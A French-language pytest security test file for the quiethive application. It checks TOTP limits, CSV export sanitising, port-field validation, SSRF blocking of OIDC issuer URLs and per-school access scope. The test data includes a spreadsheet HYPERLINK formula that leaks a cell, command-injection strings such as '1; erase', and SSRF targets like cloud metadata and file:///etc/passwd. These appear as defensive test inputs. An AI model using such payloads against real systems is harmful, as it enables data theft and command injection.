"""Revue de sécurité : double authentification, messages de connexion, exports, ports, destinations sortantes,
périmètre du directeur, taille des imports, sessions après réinitialisation."""
import csv
import io
import re

import httpx
import pyotp
import pytest
from pydantic import ValidationError
from sqlalchemy import func, select

from quiethive import db as dbm
from quiethive import reseau
from quiethive.auth import base as ab
from quiethive.auth.oidc import OidcConfig
from quiethive.models import Equipement, Etablissement, Journal, Utilisateur, WebSession
from quiethive.services import admin, fichiers
from quiethive.services import schemas as sc
from quiethive.services.ctx import Invalide, Refus
from quiethive.web.app import create_app
from quiethive.web.ratelimit import ECHECS_TOTP

APP = create_app()
MDP = "Totp-Securite-2026!"


async def _client(hote="beaulieu.quiethive.test"):
    return httpx.AsyncClient(transport=httpx.ASGITransport(app=APP), base_url=f"http://{hote}", follow_redirects=True)


async def _csrf(c, url="/connexion"):
    r = await c.get(url)
    return re.search(r'name="csrf" content="([^"]+)"', r.text).group(1), r


@pytest.fixture
async def compte_totp(ctx_de):
    """Un compte local avec double authentification active, propre à ces tests."""
    adm = await ctx_de("beaulieu", "admin")
    u = await adm.db.scalar(select(Utilisateur).where(Utilisateur.login == "secu.totp"))
    if u is None:
        u, _ = await admin.creer_utilisateur(adm, sc.UtilisateurIn(login="secu.totp", nom="Test TOTP", mot_de_passe=MDP))
    secret = pyotp.random_base32()
    u.totp_secret_enc, u.totp_actif = await ab.chiffrer_totp(secret), True
    await adm.db.commit()
    ECHECS_TOTP.reset(f"totp|u:{u.id}")
    return u, secret


async def _jusqu_au_code(c):
    csrf, _ = await _csrf(c)
    r = await c.post("/connexion", data={"csrf": csrf, "login": "secu.totp", "mot_de_passe": MDP})
    assert r.url.path == "/connexion/totp"
    return re.search(r'name="csrf" content="([^"]+)"', r.text).group(1)


async def test_codes_totp_limites_par_compte_meme_en_se_reconnectant(compte_totp):
    async with await _client() as c:
        for _ in range(5):
            csrf = await _jusqu_au_code(c)          # nouvelle session à chaque fois
            r = await c.post("/connexion/totp", data={"csrf": csrf, "code": "000000"})
            assert "code incorrect" in r.text
        csrf = await _jusqu_au_code(c)
        r = await c.post("/connexion/totp", data={"csrf": csrf, "code": pyotp.TOTP(compte_totp[1]).now()})
        assert r.status_code == 429 and "trop de codes incorrects" in r.text


async def test_un_code_totp_ne_sert_qu_une_fois(compte_totp):
    u, secret = compte_totp
    code = pyotp.TOTP(secret).now()
    async with await _client() as c:
        csrf = await _jusqu_au_code(c)
        r = await c.post("/connexion/totp", data={"csrf": csrf, "code": code})
        assert r.url.path == "/"
    async with await _client() as c:
        csrf = await _jusqu_au_code(c)
        r = await c.post("/connexion/totp", data={"csrf": csrf, "code": code})
        assert "code incorrect" in r.text


async def test_desactiver_la_double_authentification_demande_le_code(compte_totp):
    u, secret = compte_totp
    async with await _client() as c:
        csrf = await _jusqu_au_code(c)
        await c.post("/connexion/totp", data={"csrf": csrf, "code": pyotp.TOTP(secret).now()})
        csrf, r = await _csrf(c, "/compte")
        assert 'name="code"' in r.text
        r = await c.post("/compte/totp/desactiver", data={"csrf": csrf, "code": "123456"})
        assert "reste active" in r.text
        # remplacer la double authentification depuis une session ouverte est refusé
        r = await c.get("/connexion/totp/activer")
        assert r.url.path == "/compte"
    async with dbm.session(u.tenant_id) as s:
        assert (await s.get(Utilisateur, u.id)).totp_actif


async def test_la_page_de_connexion_n_affiche_pas_un_texte_venu_de_l_adresse(demo):
    async with await _client() as c:
        r = await c.get("/connexion", params={"erreur": "Appelez le 08 99 99 99 99"})
        assert "08 99" not in r.text
        r = await c.get("/connexion", params={"erreur": "identifiants"})
        assert "Identifiant ou mot de passe incorrect" in r.text


async def test_un_echec_de_connexion_garde_son_message_dans_la_session(demo):
    async with await _client() as c:
        csrf, _ = await _csrf(c)
        r = await c.post("/connexion", data={"csrf": csrf, "login": "personne", "mot_de_passe": "x" * 12})
        assert r.url.path == "/connexion" and not r.url.query and "incorrect" in r.text


async def test_export_csv_neutralise_les_formules(ctx_de):
    adm = await ctx_de("beaulieu", "admin")
    import datetime as dt
    piege = Journal(tenant_id=adm.tenant.id, ts=dt.datetime.now(dt.UTC), categorie="auth", action="echec_connexion",
                    origine="auth",
                    acteur='=HYPERLINK("http://exemple.invalid/?"&A1;"x")', details={"ip": "192.0.2.1"})
    lignes = list(csv.reader(io.StringIO(await admin.journal_csv(adm, [piege])), delimiter=";"))
    assert all(not v.startswith(("=", "+", "-", "@")) for v in lignes[1])
    assert "'=HYPERLINK(\"http://exemple.invalid/?\"&A1;\"x\")" in lignes[1]          # colonne acteur
    assert fichiers.cellule("-1+2") == "'-1+2" and fichiers.cellule("Salle 01") == "Salle 01"
    assert fichiers.lire("nom\n'=1+1\n".encode(), "x.csv") == [{"nom": "=1+1"}]


def test_le_port_d_une_borne_est_un_identifiant_d_interface():
    for ok in ("1", "1/0/12", "Gi1/0/3", "A1", "ethernet1/1"):
        assert sc.BorneIn(libelle="b", port=ok).port == ok
    assert sc.BorneIn(libelle="b", port=" 1 ").port == "1"          # espaces retirés à la saisie
    for ko in ("1\nreload", "1; erase", "1 && x", "1|2", "-1"):
        with pytest.raises(ValidationError):
            sc.BorneIn(libelle="b", port=ko)


@pytest.mark.parametrize("url", ["http://127.0.0.1:8200", "http://169.254.169.254/latest/meta-data/",
                                 "http://openbao:8200", "https://localhost/realms/x", "http://[::1]/",
                                 "https://idp.exemple.fr/realms/x#/.well-known", "https://u:p@idp.exemple.fr",
                                 "file:///etc/passwd"])
def test_destinations_oidc_interdites(url):
    with pytest.raises(ValidationError):
        OidcConfig(issuer=url, client_id="quiethive")


def test_destinations_oidc_permises():
    for url in ("https://ent.exemple.fr/oidc", "http://10.0.0.5:8080/realms/ecoles", "https://keycloak:8443/realms/x"):
        assert OidcConfig(issuer=url, client_id="q").issuer == url
    with pytest.raises(reseau.DestinationInterdite):
        reseau.verifier_url("ldaps://127.0.0.1:636", ("ldaps",))


async def test_resolution_vers_une_adresse_locale_refusee():
    with pytest.raises(reseau.DestinationInterdite):
        await reseau.verifier_resolution("localhost.", 443)


async def test_le_directeur_reste_dans_son_etablissement(ctx_de):
    d = await ctx_de("beaulieu", "dir.jaures")
    bornes = await admin.bornes(d)
    assert bornes and all(any(s.etablissement_id == d.user.etablissement_id for s in b.salles) for b in bornes)
    autre = await d.db.scalar(select(Etablissement).where(Etablissement.id != d.user.etablissement_id))
    martin = await d.db.scalar(select(Utilisateur).where(Utilisateur.login == "mme.martin"))
    with pytest.raises(Refus):
        await admin.modifier_utilisateur(d, martin.id, sc.UtilisateurMaj(etablissement_id=autre.id))
    adm = await ctx_de("beaulieu", "admin")
    assert len(await admin.bornes(adm)) > len(bornes)


async def test_alertes_du_directeur_limitees_a_son_ecole(ctx_de):
    adm = await ctx_de("beaulieu", "admin")
    eqs = (await adm.db.scalars(select(Equipement))).all()
    d = await ctx_de("beaulieu", "dir.jaures")
    les_siens = {b.switch_id for b in await admin.bornes(d)}
    etranger = next(e for e in eqs if e.id not in les_siens and e.methode != "api")
    from quiethive.models import Alerte
    adm.db.add(Alerte(tenant_id=adm.tenant.id, type="injoignable", cle=f"secu:{etranger.id}",
                      message="test", equipement_id=etranger.id))
    await adm.db.commit()
    assert any(a.cle == f"secu:{etranger.id}" for a in await admin.alertes(adm))
    assert not any(a.cle == f"secu:{etranger.id}" for a in await admin.alertes(d))


def test_import_trop_volumineux():
    with pytest.raises(Invalide):
        fichiers.lire(b"x" * (fichiers.TAILLE_MAX + 1), "gros.csv")


async def test_reinitialiser_le_mot_de_passe_ferme_les_sessions(ctx_de, compte_totp):
    u, _ = compte_totp
    async with dbm.session() as s:
        await ab.creer_session(s, etape="ok", tenant_id=u.tenant_id, utilisateur_id=u.id)
    adm = await ctx_de("beaulieu", "admin")
    await admin.modifier_utilisateur(adm, u.id, sc.UtilisateurMaj(mot_de_passe=MDP))
    async with dbm.session() as s:
        assert await s.scalar(select(func.count()).select_from(WebSession)
                              .where(WebSession.utilisateur_id == u.id)) == 0
